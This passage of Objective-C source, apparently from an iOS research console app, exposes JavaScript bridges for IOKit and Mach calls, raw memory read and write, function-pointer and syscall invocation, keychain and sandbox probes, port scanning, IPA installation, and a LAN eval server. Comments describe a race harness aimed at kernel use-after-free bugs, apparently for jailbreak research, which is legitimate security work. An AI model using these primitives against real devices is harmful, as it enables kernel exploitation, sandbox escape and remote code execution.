                if (![fm fileExistsAtPath:full]) [fm createFileAtPath:full contents:[NSData data] attributes:nil];
                NSFileHandle *fh=[NSFileHandle fileHandleForWritingAtPath:full];
                if (!fh) return @{@"ok":@NO, @"error":@"cannot open"};
                @try {
                    [fh seekToEndOfFile];
                    [fh writeData:data];
                    [fh closeFile];
                } @catch (NSException *e) {
                    return @{@"ok":@NO, @"error":(e.reason?:@"append failed")};
                }
                NSDictionary *a=[fm attributesOfItemAtPath:full error:NULL];
                return @{@"ok":@YES, @"path":path, @"bytes":@(data.length), @"size":@([a[NSFileSize] longLongValue])};
            };
            ctx[@"fileInfo"]=^NSDictionary*(NSString *path){
                if (![path isKindOfClass:[NSString class]] || path.length==0)
                    return @{@"ok":@NO, @"error":@"path required"};
                NSString *full=docPath(path);
                NSFileManager *fm=[NSFileManager defaultManager];
                NSDictionary *attr=[fm attributesOfItemAtPath:full error:NULL];
                if (!attr) return @{@"ok":@NO, @"exists":@NO, @"path":full};
                BOOL isDir=[attr[NSFileType] isEqualToString:NSFileTypeDirectory];
                NSDate *mt=attr[NSFileModificationDate];
                return @{@"ok":@YES, @"exists":@YES, @"name":[full lastPathComponent], @"path":full,
                         @"size":@([attr[NSFileSize] longLongValue]), @"isDir":@(isDir),
                         @"mtime":@(mt ? [mt timeIntervalSince1970] : 0)};
            };
            ctx[@"fileCopy"]=^NSDictionary*(NSString *src, NSString *dst){
                if (![src isKindOfClass:[NSString class]] || ![dst isKindOfClass:[NSString class]])
                    return @{@"ok":@NO, @"error":@"src/dst required"};
                NSString *full=docPath(dst);
                [[NSFileManager defaultManager] createDirectoryAtPath:[full stringByDeletingLastPathComponent]
                                          withIntermediateDirectories:YES attributes:nil error:nil];
                NSError *e=nil;
                BOOL ok=[[NSFileManager defaultManager] copyItemAtPath:docPath(src) toPath:full error:&e];
                if (!ok) {
                    // 覆盖式复制：目标已存在时先删再拷
                    [[NSFileManager defaultManager] removeItemAtPath:full error:nil];
                    ok=[[NSFileManager defaultManager] copyItemAtPath:docPath(src) toPath:full error:&e];
                }
                if (!ok) return @{@"ok":@NO, @"error":(e.localizedDescription?:@"copy failed")};
                NSDictionary *a=[[NSFileManager defaultManager] attributesOfItemAtPath:full error:NULL];
                return @{@"ok":@YES, @"src":src, @"dst":dst, @"bytes":@([a[NSFileSize] longLongValue])};
            };
            ctx[@"listDir"]=^NSString*(NSString *path){
                NSError *e; NSArray *f=[[NSFileManager defaultManager] contentsOfDirectoryAtPath:docPath(path) error:&e];
                return f?[f componentsJoinedByString:@"\n"]:[NSString stringWithFormat:@"[listDir error] %@",e.localizedDescription];
            };

            // XPC 桥接
            ctx[@"xpcLookup"]=^NSString*(NSString *svc){ return lookUp([svc UTF8String])!=MACH_PORT_NULL?@"REACHABLE":@"NOT_REACHABLE"; };
            ctx[@"xpcProbe"]=^NSString*(NSString *svc){ return probeService([svc UTF8String]); };
            ctx[@"xpcSend"]=^NSString*(NSString *svc, NSString *selector, NSString *payloadJSON){
                xpc_object_t msg=xpc_dictionary_create(NULL,NULL,0);
                xpc_dictionary_set_string(msg,"selector",[selector UTF8String]);
                if(payloadJSON && payloadJSON.length){
                    NSData *jd=[payloadJSON dataUsingEncoding:NSUTF8StringEncoding];
                    id json=[NSJSONSerialization JSONObjectWithData:jd options:0 error:nil];
                    if([json isKindOfClass:[NSDictionary class]])
                        for(NSString *k in json) xpc_dictionary_set_value(msg,[k UTF8String],xpcFromObj(json[k]));
                }
                return xpcSendRaw([svc UTF8String],msg,2.5);
            };

            // === 新增原生桥（一次性补齐，之后加桥只改 bridge_*.js，零重编译）===
            ctx[@"tcpConnect"]=^(NSString *h, NSNumber *p){ return tcpProbe(h,[p intValue],0.3,nil); };
            ctx[@"tcpScan"]=^(NSString *h, NSNumber *s, NSNumber *e){ return tcpScanRange(h,[s intValue],[e intValue]); };
            ctx[@"tcpSend"]=^(NSString *h, NSNumber *p, NSString *hex){ return tcpProbe(h,[p intValue],2.0,hex); };
            ctx[@"canOpenURL"]=^(NSString *scheme){ return canOpenURLStr(scheme); };
            ctx[@"openURL"]=^(NSString *url){ return openURLStr(url); };
            ctx[@"installIPA"]=^(NSString *url){ return installIPANative(url); };
            // V2.6.1：资源包命令（半自动化：脚本可自管理资源包）
            RYResourcePackManager *rpm = [RYResourcePackManager shared];
            ctx[@"packList"]   = ^NSArray *{ return [rpm cmdPackList]; };
            ctx[@"packInfo"]   = ^(NSString *k){ return [rpm cmdPackInfo:k]; };
            ctx[@"packSet"]    = ^(NSString *k, NSNumber *en){ return [rpm cmdPackSet:k enabled:[en boolValue]]; };
            ctx[@"packRemove"] = ^(NSString *k){ return [rpm cmdPackRemove:k]; };
            ctx[@"packBridge"] = ^(NSString *k, NSString *b, NSNumber *en){ return [rpm cmdPackBridge:k bridge:b enabled:[en boolValue]]; };
            ctx[@"packImport"] = ^(NSString *p){ return [rpm cmdPackImport:p]; };
            // 远程连接（V2.4.24）：iPad 主动出站连 RyConsoleServer
            ctx[@"remoteConnect"]    = ^(NSString *baseURL, NSString *token){ return rmtStart(baseURL, token); };
            ctx[@"remoteDisconnect"] = ^NSString*(void){ return rmtStop(); };
            ctx[@"remoteStatus"]     = ^NSString*(void){ return rmtStatus(); };
            ctx[@"getPasteboard"]=^NSString*{ return getPasteboardStr(); };
            ctx[@"setPasteboard"]=^(NSString *s){ return setPasteboardStr(s); };
            ctx[@"appInfo"]=^NSString*{ return appInfoStr(); };
            ctx[@"getPid"]=^NSNumber*{ return @(getPidInt()); };
            ctx[@"getEntitlements"]=^NSString*{ return getEntitlementsStr(); };
            ctx[@"iosurfaceProbe"]=^NSString*{ return iosurfaceProbeStr(); };
            // A1 框架层 IOSurface 桥 (乙路线: 持久持有 surface + 属性 set/get + release 竞态)
            ctx[@"iosurfaceCreate"]=^(NSDictionary *props){ return iosurfaceCreateNative(props); };
            ctx[@"iosurfaceGetID"]=^(NSNumber *h){ return iosurfaceGetIDNative(h); };
            ctx[@"iosurfaceSetValue"]=^(NSNumber *h, NSString *k, NSString *v){ return iosurfaceSetValueNative(h,k,v); };
            ctx[@"iosurfaceGetValue"]=^(NSNumber *h, NSString *k){ return iosurfaceGetValueNative(h,k); };
            ctx[@"iosurfaceRelease"]=^(NSNumber *h){ return iosurfaceReleaseNative(h); };
            ctx[@"iosurfaceLookup"]=^(NSNumber *cid){ return iosurfaceLookupNative(cid); };
            // V2.4.27 WS1: IOSurface 后备内存观测通道（挂现有 gSurfRegistry，句柄语义不变）
            ctx[@"iosurfaceBaseAddress"]=^(NSNumber *h){ return iosurfaceBaseAddressNative(h); };
            // opts 用 JSValue 收（V2.4.19 坑：undefined 会被 JSC 转成非零 NSNumber），
            // 显式判 undefined/null 后才 toNumber，省略 = 默认只读锁
            ctx[@"iosurfaceLock"]=^(NSNumber *h, JSValue *optsV){
                NSNumber *opts = nil;
                if (optsV && ![optsV isUndefined] && ![optsV isNull]) opts = [optsV toNumber];
                return iosurfaceLockNative(h, opts);
            };
            ctx[@"iosurfaceUnlock"]=^(NSNumber *h, JSValue *seedV){
                NSNumber *seed = nil;
                if (seedV && ![seedV isUndefined] && ![seedV isNull]) seed = [seedV toNumber];
                return iosurfaceUnlockNative(h, seed);
            };
            ctx[@"iosurfaceRead"]=^(NSNumber *h, NSNumber *off, NSNumber *len){ return iosurfaceReadNative(h, off, len); };
            ctx[@"iosurfaceWrite"]=^(NSNumber *h, NSNumber *off, id data){ return iosurfaceWriteNative(h, off, data); };
            ctx[@"mkdir"]=^(NSString *n){ return mkdirStr(n); };
            ctx[@"nsxpcProbe"]=^(NSString *svc){ return probeService([svc UTF8String]); };

            // V3 决定性原语集: 打开/调用/映射/关闭 IOKit UserClient + 枚举 IORegistry + 进程/sysctl
            ctx[@"iokitOpen"]=^(NSString *cls, NSNumber *t){ return @(iokitOpenNative(cls, [t intValue])); };
            ctx[@"iokitCall"]=^(NSNumber *conn, NSNumber *sel, NSArray *inp){ return iokitCallNative([conn longValue], [sel unsignedIntValue], inp); };
            // V3 (b): struct/OOL 输入探针原语 —— 标量 + inputStruct 字节均可发，输出 struct 以 base64 回传
            ctx[@"iokitCallStruct"]=^(NSNumber *conn, NSNumber *sel, NSArray *scalarInputs, NSString *structB64, NSNumber *outSize){
                NSData *sd = nil;
                if ([structB64 isKindOfClass:[NSString class]] && structB64.length) sd = [[NSData alloc] initWithBase64EncodedString:structB64 options:0];
                NSUInteger os = [outSize unsignedIntegerValue];
                return iokitCallStructNative([conn longValue], [sel unsignedIntValue], scalarInputs, sd, os);
            };
            // V2.4.29：可控标量输出个数的 IOConnectCallMethod（修复 outCnt 硬编码 16 缺陷，见 iokitCallExNative）
            ctx[@"iokitCallEx"]=^(NSNumber *conn, NSNumber *sel, NSArray *scalarInputs, NSString *structB64, NSNumber *sout, NSNumber *osz){
                NSData *sd = nil;
                if ([structB64 isKindOfClass:[NSString class]] && structB64.length) sd = [[NSData alloc] initWithBase64EncodedString:structB64 options:0];
                return iokitCallExNative([conn longValue], [sel unsignedIntValue], scalarInputs, sd,
                                         [sout unsignedIntegerValue], [osz unsignedIntegerValue]);
            };
            ctx[@"b64Bytes"]=^(NSString *b64){ return b64ToBytes(b64); };
            ctx[@"iokitMap"]=^(NSNumber *conn, NSNumber *mt){ return iokitMapNative([conn longValue], [mt unsignedIntValue]); };
            ctx[@"iokitClose"]=^(NSNumber *conn){ return @(iokitCloseNative([conn longValue])); };
            ctx[@"iokitEnum"]=^{ return iokitEnumNative(); };
            ctx[@"sysctlGet"]=^(NSString *n){ return sysctlGetNative(n); };

            // ---- V2 扩展桥（2026-09-13）: XPC 结构化 / dyld 符号 / 沙盒 / 钥匙串 / 进程 ----
            ctx[@"xpcConn"]=^(NSString *svc){ return xpcConnNative(svc); };
            ctx[@"xpcSendMsg"]=^(NSNumber *h, NSDictionary *msg, NSNumber *timeoutSec){ return xpcSendMsgNative([h longValue], msg, [timeoutSec doubleValue]); };
            ctx[@"xpcSendMsgFd"]=^(NSNumber *h, NSDictionary *msg, NSNumber *timeoutSec, NSArray *fdKeys){ return xpcSendMsgFdNative([h longValue], msg, [timeoutSec doubleValue], fdKeys); };
            ctx[@"xpcSendObj"]=^(NSNumber *h, id ptrHex, NSNumber *timeoutSec, NSArray *fdKeys){ return xpcSendObjNative([h longValue], ptrHex, [timeoutSec doubleValue], fdKeys); };
            ctx[@"fdPread"]=^(NSNumber *fdN, NSNumber *offsetN, NSNumber *lenN){ return fdPreadNative((int)[fdN intValue], [offsetN longLongValue], [lenN longLongValue]); };
            // ---- V2.4.32 CoreMedia Fig* 桥：协议构造下沉到桥侧（raw 注入只认托管指针）----
            ctx[@"xpcFigCreateMessage"]=^(id op){ return xpcFigCreateMessageNative(op); };
            ctx[@"xpcFigSetCFURL"]=^(id msgHex, id key, id path){ return xpcFigSetCFURLNative(msgHex, key, path); };
            ctx[@"xpcFigBeginEstablishing"]=^(id msgHex){ return xpcFigBeginEstablishingNative(msgHex); };
            ctx[@"xpcFigCreateRecipient"]=^(id a0, id a1, id a2, id a3){ return xpcFigCreateRecipientNative(a0, a1, a2, a3); };
            ctx[@"xpcRawRelease"]=^(id ptrHex){ return xpcRawReleaseNative(ptrHex); };
            ctx[@"xpcClose"]=^(NSNumber *h){ return xpcCloseNative([h longValue]); };
            ctx[@"machLookUp"]=^(NSString *svc){ return machLookUpNative(svc); };
            ctx[@"dlopenFW"]=^(NSString *p, NSNumber *mode){ return dlopenFWNative(p, [mode intValue]); };
            ctx[@"dlsymAddr"]=^(NSNumber *h, NSString *name){ return dlsymAddrNative([h unsignedLongLongValue], name); };
            ctx[@"sandboxCheck"]=^(NSString *op){ return sandboxCheckNative(op); };
            ctx[@"keychainProbe"]=^(NSString *cls, NSString *svc, NSString *acct){ return keychainProbeNative(cls, svc, acct); };
            ctx[@"procListPids"]=^{ return procListPidsNative(); };
            ctx[@"posixSpawn"]=^(NSString *path, NSArray *argvArr, NSNumber *timeoutMs){ return posixSpawnNative(path, argvArr, [timeoutMs doubleValue]/1000.0); };

            // ---- V2.1 ObjC runtime 桥（2026-09-13）: 万用钥匙, 私有类直接驱动 ----
            ctx[@"objc_getClass"]=^(NSString *n){ return objcGetClassNative(n); };
            ctx[@"sel_registerName"]=^(NSString *n){ return objcSelNative(n); };
            ctx[@"objc_msgSend"]=^(id recv, NSString *sel, NSArray *args){ return objcMsgSendNative(recv, sel, args); };
            ctx[@"objcDesc"]=^(id hex){ return objcDescNative(hex); };

            // ---- V2.2 安全封装 + 读映射内存：与原生桥同级的全局原语 ----
            //   objc_msgSendSafe：结构化错误返回，参数 >7 拒绝，调用方 JSON.parse 即可区分成败
            //   memRead：给定 objc_msgSend 返回的指针(句柄)，把那块映射内存 dump 成 hex
            ctx[@"objc_msgSendSafe"]=^(id recv, NSString *sel, NSArray *args){ return objcMsgSendSafeNative(recv, sel, args); };
            ctx[@"memRead"]=^(NSString *hex, NSNumber *len){ return memReadNative(hex, len); };
            ctx[@"memWrite"]=^(NSString *addrHex, id data){ return memWriteNative(addrHex, data); };
            ctx[@"threadBatches"]=^{ return raceThreadBatchesNative(); };

            // ---- V2.4.13 环境 / 网络原语 ----
            ctx[@"envState"]      = ^{ return RYEnvironmentStateJSON(); };
            // ★ V2.4.18：凭据原语（专查 uid/euid/gid/egid/所在组，原始数值保留）
            ctx[@"envCred"]       = ^{ return RYCredJSON(); };
            // ★ V2.4.15：默认**不停服务端**（半自动工作流不该被重置打断）；要停就 envReset(true)
            // ★ V2.4.18 修复回归：JSC 把无参 undefined 转成 NSNumber(非零/NaN)→boolValue=YES，
            //   导致 envReset() 无参反而停了服务端（违背 V2.4.15 设计）。改用 JSValue 参数，
            //   显式判 undefined/null 才默认 NO；envReset(true)/envReset(false) 仍按调用方意图。
            ctx[@"envReset"]      = ^(JSValue *stopServer){
                BOOL stop = (stopServer && ![stopServer isUndefined] && ![stopServer isNull]) ? [stopServer toBool] : NO;
                return RYResetEnvironment(stop);
            };
            ctx[@"envIP"]         = ^{ return RYInterfaceIPsJSON(); };
            ctx[@"envNet"]        = ^{ return RYNetworkEndpointsJSON(); };
            ctx[@"envServerStart"]= ^NSString*(NSNumber *port){
                int p = [port intValue]; if (p < 1 || p > 65535) p = 8899;
                // ★ 网都没有 → 不启动，直接报错（用户要求：无网络直接无法监听并报错）
                NSString *nej = RYNetworkEndpointsJSON();
                NSDictionary *net = [NSJSONSerialization JSONObjectWithData:[nej dataUsingEncoding:NSUTF8StringEncoding]
                                                                    options:0 error:NULL];
                if (![net isKindOfClass:[NSDictionary class]] || ![net[@"hasAny"] boolValue]) {
                    return @"{\"ok\":false,\"error\":\"无可用网络：既没连 Wi-Fi 也没开蜂窝/热点，无法对外提供可达地址（监听已取消）\",\"urls\":[]}";
                }
                RYAutorunStart(p, nil, nil);
                NSMutableArray *urls = [NSMutableArray array];
                NSArray *all = net[@"all"];
                if ([all isKindOfClass:[NSArray class]]) {
                    for (NSDictionary *e in all) {
                        NSString *ip = e[@"ip"]; if (!ip) continue;
                        [urls addObject:[NSString stringWithFormat:
                            @"{\"kind\":\"%@\",\"if\":\"%@\",\"ip\":\"%@\",\"url\":\"http://%@:%d/ping\"}",
                            e[@"kind"] ?: @"other", e[@"if"] ?: @"?", ip, ip, p]];
                    }
                }
                return [NSString stringWithFormat:@"{\"ok\":true,\"port\":%d,\"ip\":\"%@\",\"urls\":[%@]}",
                        p, RYReachableIP(), [urls componentsJoinedByString:@","]];
            };
            ctx[@"envServerStop"] = ^{ return RYAutorunStop(); };
            ctx[@"envServerStatus"]=^{ return RYAutorunStatus(); };

            // ---- V2.3 callPtr：C 函数指针调用（FFI）—— 补齐 dlopen/dlsym 之后的最后一环 ----
            //   规格：RYCONSOLE_CALLPTR_SPEC.md。只支持整型/指针返回；函数地址会先做可读性体检。
            //   ★ 崩溃兜底对它同样生效（调用坏函数 → guarded:true），内核 panic 除外。
            ctx[@"callPtr"]=^(NSString *addrHex, NSArray *args, NSDictionary *opts){ return callPtrNative(addrHex, args, opts); };

            // ---- V2.4.21 变参修复（callPtr 缺陷报告）----
            //   callVariadic：变参函数（syscall/printf 族）真·ABI 上栈调用，errno 透传；
            //   syscallN：syscall 号段校验 + csops(45) 死亡名单拦截，越界不再 SIGSYS 自杀。
            ctx[@"callVariadic"]=^(NSString *addrHex, NSArray *args, NSDictionary *opts){ return callVariadicNative(addrHex, args, opts); };
            ctx[@"syscallN"]=^(JSValue *numVal, NSArray *args, NSDictionary *opts){ return syscallNNative(numVal, args, opts); };

            // ---- V2.2 保活状态（只读）：保活由 Autorun 监听开关驱动，JS 只能查不能改 ----
            ctx[@"keepAliveStatus"]=^{ return [[RYKeepAlive shared] statusLine]; };
            ctx[@"keepAliveInfo"]=^{ return [[RYKeepAlive shared] statusJSON]; };

            // ---- V2.2 实时活动（灵动岛）状态（只读）：{"available":bool,"active":bool} ----
            ctx[@"liveActivityStatus"]=^{
                return [NSString stringWithFormat:@"{\"available\":%@,\"active\":%@}",
                        ryLiveActivityAvailable() ? @"true" : @"false",
                        ryLiveActivityActive() ? @"true" : @"false"];
            };

            // ---- V2.2.6 崩溃兜底（只读状态 + 开关）----
            //   默认开：执行会被自动套上检查点，用户态信号崩溃 → 变成"触发崩溃，已兜底"返回
            //   crashGuardSet(0) 关掉 → 恢复真崩（想在探针里用 pid 差分定位崩溃时用）
            ctx[@"crashGuardStatus"]=^NSString*{ return RYGuardStatusJSON(); };
            ctx[@"crashGuardSet"]=^(NSNumber *on){ RYGuardSetEnabled([on intValue] != 0); return RYGuardStatusJSON(); };

            // ---- AI / Autorun 辅助原语（探针迭代常用；每次执行都是全新 ctx，跨轮状态请落盘）----
            // 限速/间隔：JavaScriptCore 没有 setTimeout，用阻塞 sleep 代替（上限 120s 防呆）
            ctx[@"sleep"]=^(NSNumber *ms){
                int m=[ms intValue];
                if(m>0 && m<=120000) usleep((useconds_t)m*1000);
                return @(m);
            };
            // 时间戳：wall=挂钟秒；mono=单调秒（测耗时不跳变）
            ctx[@"now"]=^NSDictionary*{
                static mach_timebase_info_data_t tb;
                if(tb.denom==0) mach_timebase_info(&tb);
                double mono=(double)mach_absolute_time()*(double)tb.numer/(double)tb.denom/1000000000.0;
                return @{@"wall":@([[NSDate date] timeIntervalSince1970]),@"mono":@(mono)};
            };
            ctx[@"fileExists"]=^(NSString *p){ return @([[NSFileManager defaultManager] fileExistsAtPath:docPath(p)]); };
            ctx[@"fileSize"]=^(NSString *p){
                NSDictionary *a=[[NSFileManager defaultManager] attributesOfItemAtPath:docPath(p) error:NULL];
                return a?@([a[NSFileSize] longLongValue]):@(-1);
            };
            // 追加写：跨轮次 checkpoint / 日志累加的唯一手段（writeFile 会整文件覆盖）
            ctx[@"fileAppend"]=^(NSString *p, NSString *content){
                NSString *fp=docPath(p);
                NSFileManager *fm=[NSFileManager defaultManager];
                if(![fm fileExistsAtPath:fp]) [fm createFileAtPath:fp contents:[NSData data] attributes:nil];
                NSFileHandle *fh=[NSFileHandle fileHandleForWritingAtPath:fp];
                if(!fh) return @"[fileAppend error] cannot open";
                @try{
                    [fh seekToEndOfFile];
                    [fh writeData:[(content?:@"") dataUsingEncoding:NSUTF8StringEncoding]];
                    [fh closeFile];
                    return @"ok";
                }@catch(NSException *e){
                    return [NSString stringWithFormat:@"[fileAppend error] %@",e.reason];
                }
            };
            ctx[@"fileDelete"]=^(NSString *p){
                NSError *e; BOOL ok=[[NSFileManager defaultManager] removeItemAtPath:docPath(p) error:&e];
                return ok?@"ok":[NSString stringWithFormat:@"[fileDelete error] %@",e.localizedDescription];
            };
            // 同步 HTTP(S)：调用 AI 后端 / 局域网服务用（比 tcpSend+hex 好用得多）
            ctx[@"httpRequest"]=^NSString*(NSDictionary *opts){ return httpRequestNative(opts); };

            // ---- Autorun 局域网执行服务（AI 在电脑端，iPad 只负责执行 + 回传）----
            // 电脑端连：http://<本机IP>:端口/ping | /eval | /submit | /result?id=
            RYAutorunSetEval(^NSString*(NSString *js){ return RYAutorunRunCapture(js); });
            ctx[@"autorunStart"]=^(NSNumber *port){ return RYAutorunStart([port intValue], nil, nil); };
            ctx[@"autorunStop"]=^NSString*{ return RYAutorunStop(); };
            ctx[@"autorunStatus"]=^NSString*{ return RYAutorunStatus(); };
            ctx[@"autorunLog"]=^NSString*{ return RYAutorunLogText(); };
            ctx[@"openAutorunPanel"]=^NSString*{ return RYAutorunOpenPanel(); };

            // require 桥库（动态加载任意 .js，零重编译即可扩展桥）
            ctx[@"require"]=^NSString*(NSString *name){
                NSString *fn=[name hasSuffix:@".js"]?name:[name stringByAppendingString:@".js"];
                NSString *src=loadScriptByName(fn);
                if(!src) return [NSString stringWithFormat:@"[require] not found: %@",name];
                if([src hasPrefix:@"[loadBundledScript]"]) return src;
                JSValue *r=[ctx evaluateScript:src];
                if(ctx.exception) return [NSString stringWithFormat:@"[require exception] %@",[ctx.exception description]];
                return (r&&![r isUndefined])?[r description]:@"(loaded)";
            };

            // ---- 崩溃定位：登记"最后调用的原语"（见 RYNotePrimitive 注释）----
            ctx[@"__ry_note"]=^BOOL(NSString *n){ RYNotePrimitive([n UTF8String]); return YES; };
            // V2.4 权限闸门：命令被禁用 → 向用户确认（后台先弹灵动岛），驳回则把错误串直接回给调用方
            ctx[@"__ry_gate"]=^NSDictionary *(NSString *n){ return [[RYPermLog shared] gateCommand:n]; };

            // ---- V2.4.3 Stage2 竞态 harness（RACE_plan_v2 · 方案A：JS 线程桥）----
            //   threadSpawn(fnBodyStr, nWorkers)：每 worker 独立 JSContext + 全套原语，起跑闸同步；
            //     worker 内可 raceBarrier(n) 会合、raceSharedSet/Get 传值、threadProgress 落盘、
            //     threadStopFlag 协作停；worker 各布检查点（兜底已 __thread 化），崩了返回 guarded。
            //   threadJoin(timeoutMs) -> {ok,threads,done,stillRunning,results:[{thread,guarded,result}]}
            ctx[@"threadSpawn"]   = ^(NSString *body, NSNumber *nw){ return raceThreadSpawnNative(body, nw); };
            ctx[@"threadJoin"]    = ^(NSNumber *timeoutMs, NSNumber *batchId){ return raceThreadJoinNative(timeoutMs, batchId); };
            ctx[@"raceBarrier"]   = ^(NSNumber *n){ return raceBarrierNative(n); };
            ctx[@"threadProgress"]= ^(NSDictionary *obj){ return raceProgressNative(obj); };
            ctx[@"threadStop"]    = ^NSString*{ atomic_store(&gRaceStop, 1); return @"{\"ok\":true,\"stopped\":true}"; };
            ctx[@"threadStopFlag"]= ^NSNumber*{ return @(atomic_load(&gRaceStop)); };
            ctx[@"raceSharedSet"] = ^(NSString *key, id val){ return raceSharedSetNative(key, val); };
            ctx[@"raceSharedGet"] = ^(NSString *key){ return raceSharedGetNative(key); };

            // ---- V2.4.5 扩展：共享原子槽 / 自动多轮 ----
            ctx[@"raceSlotSet"]  = ^(NSNumber *idx, id v){ return raceSlotSetNative(idx, v); };
            ctx[@"raceSlotGet"]  = ^(NSNumber *idx){ return raceSlotGetNative(idx); };
            ctx[@"raceAtomicAdd"]= ^(NSNumber *idx, id d){ return raceAtomicAddNative(idx, d); };
            ctx[@"raceAtomicCas"]= ^(NSNumber *idx, id e, id s){ return raceAtomicCasNative(idx, e, s); };
            ctx[@"raceRounds"]   = ^(NSString *body, NSNumber *nw, NSNumber *rc, NSNumber *tmo){
                return raceRoundsNative(body, nw, rc, tmo); };

            // ---- V2.4.20 Tier 3 原生 Mach 竞态桥（RACE_plan_v2 §3）：绕 bridge_iokit 用户态体检，直打内核 UAF ----
            //   返回值约定：数字类返 long（负 kr=失败，0 需结合语义判断）；iokitCallPort 返对象（同 iokitCall 形态）。
            //   仅操作本进程自 alloc 的 port/vm，不会误伤系统 key port；竞态本身即研究目标（沙盒可达）。
            ctx[@"portAlloc"]      = ^{ return @(portAllocNative()); };
            ctx[@"portInsertRight"]= ^(NSNumber *n){ return @(portInsertRightNative([n longValue])); };
            ctx[@"portDealloc"]    = ^(NSNumber *n){ return @(portDeallocNative([n longValue])); };
            ctx[@"portDestroy"]    = ^(NSNumber *n){ return @(portDestroyNative([n longValue])); };
            ctx[@"portModRefs"]    = ^(NSNumber *n, NSNumber *r, NSNumber *d){ return @(portModRefsNative([n longValue], [r intValue], [d intValue])); };
            ctx[@"portType"]       = ^(NSNumber *n){ return @(portTypeNative([n longValue])); };
            ctx[@"vmAlloc"]        = ^(NSNumber *sz){ return @(vmAllocNative([sz unsignedLongLongValue])); };
            ctx[@"vmDealloc"]      = ^(NSNumber *a, NSNumber *sz){ return @(vmDeallocNative([a unsignedLongLongValue], [sz unsignedLongLongValue])); };
            // V2.4.35：memAlloc/memFree = vmAlloc/vmDealloc 的别名（Ry-JB #22 习惯名；vmAlloc 本就是可持久使用的地址、非一次性 {buf} 缓冲）
            ctx[@"memAlloc"]       = ^(NSNumber *sz){ return @(vmAllocNative([sz unsignedLongLongValue])); };
            ctx[@"memFree"]        = ^(NSString *addrHex, NSNumber *sz){ return @(vmDeallocNative((unsigned long long)objcHexToPtr(addrHex), [sz unsignedLongLongValue])); };
            // V2.4.35：mach OOL 消息收发（超时版）——timeout 是 mach_msg 第 6 形参，MACH_RCV_TIMEOUT 实现，不再挂死 eval
            ctx[@"machMsgSend"]    = ^(NSNumber *p, NSString *hex, NSNumber *sz){ return machMsgSendNative([p longValue], hex, [sz unsignedLongLongValue]); };
            ctx[@"machMsgRecv"]    = ^(NSNumber *p, NSNumber *sz, NSNumber *t){ return machMsgRecvNative([p longValue], [sz unsignedLongLongValue], [t longValue]); };
            // V2.4.36：结构化 OOL 封装（#24 P1）——旧两个签名保留不动，供 A/B 回归对照
            ctx[@"machMsgSendOol"] = ^(NSDictionary *opts){ return machMsgSendOolNative(opts); };
            ctx[@"machMsgRecvOol"] = ^(NSDictionary *opts){ return machMsgRecvOolNative(opts); };
            // ★ 打通 Tier 1：直接对 port name（含已 iokitClose 的 conn）发 IOConnectCallMethod，跳过 ryConnProblem 拦截
            ctx[@"iokitCallPort"]  = ^(NSNumber *conn, NSNumber *sel, NSArray *inp){ return iokitCallPortNative([conn longValue], [sel unsignedIntValue], inp); };

            // 给所有原生原语套一层"点名"包装。
            //   · 跳过 __ry_* 自身、跳过 print（print 调用太频繁，会把真正的凶手冲掉）
            //   · 只包函数，其它类型（对象/常量）原样不动
            //   · 用 (function(n,fn){...}) 闭包逐层绑定名字，不能用 for 里的 k（闭包共享变量坑）
            [ctx evaluateScript:
                @"(function(){var g=this;var keys=Object.keys(g);for(var i=0;i<keys.length;i++){"
                @"var k=keys[i];"
                @"if(k==='__ry_note'||k==='print'||k.indexOf('__ry_')===0)continue;"
                @"var f=g[k];"
                @"if(typeof f!=='function')continue;"
                @"g[k]=(function(n,fn){return function(){try{var r=__ry_gate(n);if(r&&r.ok===false)return JSON.stringify({ok:false,error:String(r.error),rejected:true,cmd:n});}catch(e){}try{__ry_note(n);}catch(e){}return fn.apply(this,arguments);};})(k,f);"
                @"}})();"];
}


// ---- 执行用户代码（流式输出，立即跳转输出页；UI 锁死，异常不崩 App）----
// ============================================================
//  崩溃兜底状态（V2.2.6）—— 定义必须在使用点（RunCode / RYExecStream）之前
// ============================================================
//  详见 §「崩溃兜底」段与 RyExec.h：执行前在**本层栈帧**布 sigsetjmp 检查点，
//  本线程发生用户态信号崩溃时由处理器 siglongjmp 回检查点 → 本次执行以
//  「触发崩溃，已兜底」返回，进程存活。
//  ✅ 覆盖：野指针 / 空函数指针 / objc_msgSend 打空 / 越界读 / JSC 爆栈（已装 altstack）
//  ❌ 不覆盖：内核 panic、看门狗卡死、非布点线程上的崩溃、外部 kill
//  ⚠ 拦下后那次执行是**被掀栈**结束的，锁/内存/JSC 可能不干净 → degraded=1，建议重启 App 复位
// ============================================================
// ★ V2.4.3：布点/跳转相关状态改 __thread（线程本地）—— 竞态 harness 的 worker 线程
//   也各布各的检查点。此前是全局单份：worker 布点会覆盖主线程的 jmp buf，
//   主线程再崩 = 跨线程 longjmp（UB）。TLS 首次触碰发生在布点时（非信号处理内），
//   处理器里访问的是已初始化的 TLV，安全。
//   保持全局的：gGuardEnabled（总开关）/ gGuardHits / gGuardSeq / gGuardDegraded（跨线程计数，
//   RYAutorunRunCapture 靠 Seq 前后差值感知"本次执行有 worker 被拦"）。
static __thread sigjmp_buf gGuardJmp;
static volatile sig_atomic_t gGuardEnabled = 1;   // 可关：关掉就恢复"真崩"（想用 pid 差分法时需要）
static __thread volatile sig_atomic_t gGuardArmed = 0;     // 1 = 当前线程已布好检查点
static __thread volatile uintptr_t    gGuardThread = 0;    // 布点线程（必须是崩的那个线程才敢跳）
static __thread volatile sig_atomic_t gGuardInHandler = 0; // 防重入
static volatile sig_atomic_t gGuardHits = 0;
static __thread volatile sig_atomic_t gGuardLastSig = 0;
static __thread volatile uintptr_t    gGuardLastAddr = 0;
static volatile sig_atomic_t gGuardDegraded = 0;
static volatile sig_atomic_t gGuardSeq = 0;       // 每拦下一次自增；执行前后比对即知"本次是否被拦"
static __thread char gGuardLastPrim[128] = {0};   // 各线程记各线程的（worker 结果自带 guardAddr）

// 布/撤检查点。★ 必须**在本层栈帧**里 sigsetjmp：
//   放到 helper 里再返回 = longjmp 回到一个已返回的帧 → 跳进已被覆盖的栈内存 → 二次崩。
//   ★★ sigsetjmp 会"返回两次"（正常路径 0、从信号跳回信号号）—— 撤点必须**只在跳回分支**做。
//      写在 sigsetjmp 之后无条件执行的话，正常路径把刚布的点立刻撤掉 → 兜底永远不触发。
//      （V2.2.6 真机日志实证过这个坑：处理器跑了、日志写了，但 gGuardArmed 已是 0 → 走了真崩老路。）
//   返回 0 = 正常进入；非 0 = 刚从信号里跳回来（值 = 信号号）
#define RY_GUARD_ARM(dst)                                            \
    do {                                                             \
        (dst) = 0;                                                   \
        if (gGuardEnabled) {                                         \
